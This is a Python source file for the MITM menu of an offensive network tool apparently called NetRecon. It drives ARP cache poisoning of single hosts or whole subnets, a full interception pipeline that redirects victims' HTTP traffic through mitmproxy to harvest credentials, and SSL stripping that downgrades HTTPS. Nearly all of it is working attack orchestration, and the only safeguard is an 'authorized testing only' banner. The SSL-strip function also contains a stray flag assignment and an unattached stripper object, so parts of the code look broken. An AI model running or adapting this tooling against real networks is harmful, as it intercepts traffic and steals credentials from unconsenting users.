"""
NetRecon — MITM TUI Menu
Interactive InquirerPy-based menu for all MITM operations.
All live displays use Rich Live panels — compatible with both
TUI menu mode and direct CLI mode.
"""

from __future__ import annotations
import time
import threading

from InquirerPy import inquirer
from InquirerPy.separator import Separator

from netrecon.utils.console import (
    console, print_section, print_info, print_success,
    print_error, print_warning,
)
from netrecon.menus.helpers import pause, ask_text, ask_number


def mitm_menu() -> None:
    """Main MITM submenu loop."""
    while True:
        console.print("\n[title]━━━ 🕵️  MITM ATTACKS ━━━[/title]")
        console.print("[danger]  ⚠  AUTHORIZED TESTING ONLY — ILLEGAL ON UNAUTHORIZED NETWORKS[/danger]")
        choice = inquirer.select(
            message="Select MITM operation:",
            pointer="❯", qmark="",
            choices=[
                {"name": "🎯  ARP Poison       — MITM single target",         "value": "arp"},
                {"name": "🌐  ARP + HTTP Proxy — Full intercept pipeline",     "value": "full"},
                {"name": "🔓  SSL Strip        — HTTPS downgrade",             "value": "ssl"},
                {"name": "📋  Status           — Active session info",          "value": "status"},
                {"name": "🛑  Stop / Cleanup   — Restore ARP + iptables",      "value": "stop"},
                Separator(),
                {"name": "⬅  Back",                                            "value": "back"},
            ],
        ).execute()

        if choice == "back":
            return

        actions = {
            "arp":    _tui_arp,
            "full":   _tui_full,
            "ssl":    _tui_ssl_strip,
            "status": _tui_status,
            "stop":   _tui_stop,
        }
        actions[choice]()


# ── ARP Poisoning ─────────────────────────────────────────────────────────────

def _tui_arp() -> None:
    print_section("ARP Cache Poisoning")
    console.print("[dim]  Positions you between a victim and the gateway.[/dim]")

    mode = inquirer.select(
        message="Target mode:",
        choices=[
            {"name": "Single host", "value": "single"},
            {"name": "Entire subnet", "value": "subnet"},
        ],
        pointer="❯",
    ).execute()

    gateway = ask_text("Gateway IP:", "192.168.1.1")
    iface   = ask_text("Interface:", "eth0")

    if mode == "single":
        target = ask_text("Victim IP:", "192.168.1.5")
    else:
        target = "all"
        subnet = ask_text("Subnet CIDR:", "192.168.1.0/24")

    interval = float(ask_number("Poison interval (sec):", 2, 1, 60))

    _run_arp_live(target, gateway, iface, interval,
                  subnet if mode == "subnet" else "192.168.1.0/24")
    pause()


def _run_arp_live(target, gateway, iface, interval, subnet) -> None:
    from netrecon.modules.arp_spoofer import ARPSpoofer
    from netrecon.engines.netfilter import enable_ip_forward
    from netrecon.commands.mitm import _build_status_panel

    enable_ip_forward()
    spoofer = ARPSpoofer(interface=iface, interval=interval)

    try:
        if target == "all":
            with console.status("[bright_cyan]Scanning subnet…[/bright_cyan]"):
                targets = spoofer.add_subnet(gateway, subnet)
            print_success(f"Resolved {len(targets)} hosts")
        else:
            with console.status(f"[bright_cyan]Resolving {target}…[/bright_cyan]"):
                t = spoofer.add_target(target, gateway)
            print_success(f"Victim MAC: {t.victim_mac}")
    except RuntimeError as e:
        print_error(str(e))
        return

    spoofer.start()
    start = time.time()
    print_info("Running… Press Ctrl+C to stop and restore.")

    try:
        from rich.live import Live
        with Live(console=console, refresh_per_second=2) as live:
            while spoofer.is_running():
                live.update(_build_status_panel(spoofer, None, None, time.time() - start))
                time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        spoofer.stop()
        from netrecon.engines.netfilter import disable_ip_forward
        disable_ip_forward()
        print_success("ARP tables restored.")


# ── Full MITM ─────────────────────────────────────────────────────────────────

def _tui_full() -> None:
    print_section("Full MITM Pipeline")
    console.print("[dim]  ARP poison + HTTP proxy + credential harvest.[/dim]")

    target     = ask_text("Victim IP:", "192.168.1.5")
    gateway    = ask_text("Gateway IP:", "192.168.1.1")
    iface      = ask_text("Interface:", "eth0")
    http_port  = int(ask_number("mitmproxy HTTP port:", 8080, 1024, 65535))
    ssl_strip  = inquirer.confirm("Enable SSL stripping?", default=False).execute()
    session_dir = ask_text("Session dir:", "output/sessions/mitm")

    from netrecon.modules.arp_spoofer import ARPSpoofer
    from netrecon.engines.netfilter import enable_ip_forward, disable_ip_forward
    from netrecon.interceptors.traffic_redirector import TrafficRedirector
    from netrecon.interceptors.http_interceptor import HTTPInterceptor
    from netrecon.commands.mitm import _build_status_panel, _run_mitmproxy

    enable_ip_forward()
    spoofer = ARPSpoofer(interface=iface)

    try:
        with console.status("[bright_cyan]Resolving ARP…[/bright_cyan]"):
            spoofer.add_target(target, gateway)
    except RuntimeError as e:
        print_error(str(e)); disable_ip_forward(); return

    spoofer.start()
    redirector  = TrafficRedirector()
    redirector.enable_http(http_port)
    interceptor = HTTPInterceptor(session_dir=session_dir)

    threading.Thread(
        target=_run_mitmproxy, args=(interceptor, http_port, ssl_strip),
        daemon=True,
    ).start()

    start = time.time()
    print_info("Full MITM active. Ctrl+C to stop.")

    try:
        from rich.live import Live
        with Live(console=console, refresh_per_second=2) as live:
            while True:
                live.update(_build_status_panel(spoofer, redirector, interceptor,
                                                 time.time() - start))
                time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        spoofer.stop()
        redirector.cleanup()
        disable_ip_forward()
        print_success(f"Done. Flows → {session_dir}/http_flows.json")
    pause()


# ── SSL Strip ─────────────────────────────────────────────────────────────────

def _tui_ssl_strip() -> None:
    print_section("SSL Strip (HTTPS Downgrade)")
    target  = ask_text("Victim IP:", "192.168.1.5")
    gateway = ask_text("Gateway IP:", "192.168.1.1")
    iface   = ask_text("Interface:", "eth0")
    _tui_full.__wrapped__ = True   # flag so we delegate with ssl_strip=True
    # Call full MITM with ssl_strip forced on
    from netrecon.modules.arp_spoofer import ARPSpoofer
    from netrecon.engines.netfilter import enable_ip_forward, disable_ip_forward
    from netrecon.interceptors.traffic_redirector import TrafficRedirector
    from netrecon.interceptors.http_interceptor import HTTPInterceptor
    from netrecon.commands.mitm import _build_status_panel, _run_mitmproxy

    enable_ip_forward()
    spoofer = ARPSpoofer(interface=iface)
    try:
        with console.status("[bright_cyan]Resolving ARP…[/bright_cyan]"):
            spoofer.add_target(target, gateway)
    except RuntimeError as e:
        print_error(str(e)); disable_ip_forward(); pause(); return

    spoofer.start()
    redirector  = TrafficRedirector()
    redirector.enable_http(8080)
    interceptor = HTTPInterceptor(session_dir="output/sessions/ssl_strip")

    threading.Thread(
        target=_run_mitmproxy, args=(interceptor, 8080, True),
        daemon=True,
    ).start()

    from netrecon.modules.ssl_stripper import SSLStripper
    stripper = SSLStripper()
    print_info("SSL stripping active — HTTPS connections will be downgraded.")
    start = time.time()

    try:
        from rich.live import Live
        with Live(console=console, refresh_per_second=2) as live:
            while True:
                panel = _build_status_panel(spoofer, redirector, interceptor, time.time() - start)
                live.update(panel)
                time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        spoofer.stop()
        redirector.cleanup()
        disable_ip_forward()
        st = stripper.stats()
        print_success(f"Done. Stripped {st['stripped']} connections.")
        if st["hsts_domains"]:
            print_warning(f"HSTS-protected domains (skipped): {', '.join(st['hsts_domains'])}")
    pause()


# ── Status ────────────────────────────────────────────────────────────────────

def _tui_status() -> None:
    from netrecon.commands.mitm import status
    status()
    pause()


# ── Stop ──────────────────────────────────────────────────────────────────────

def _tui_stop() -> None:
    from netrecon.commands.mitm import stop
    stop()
    pause()
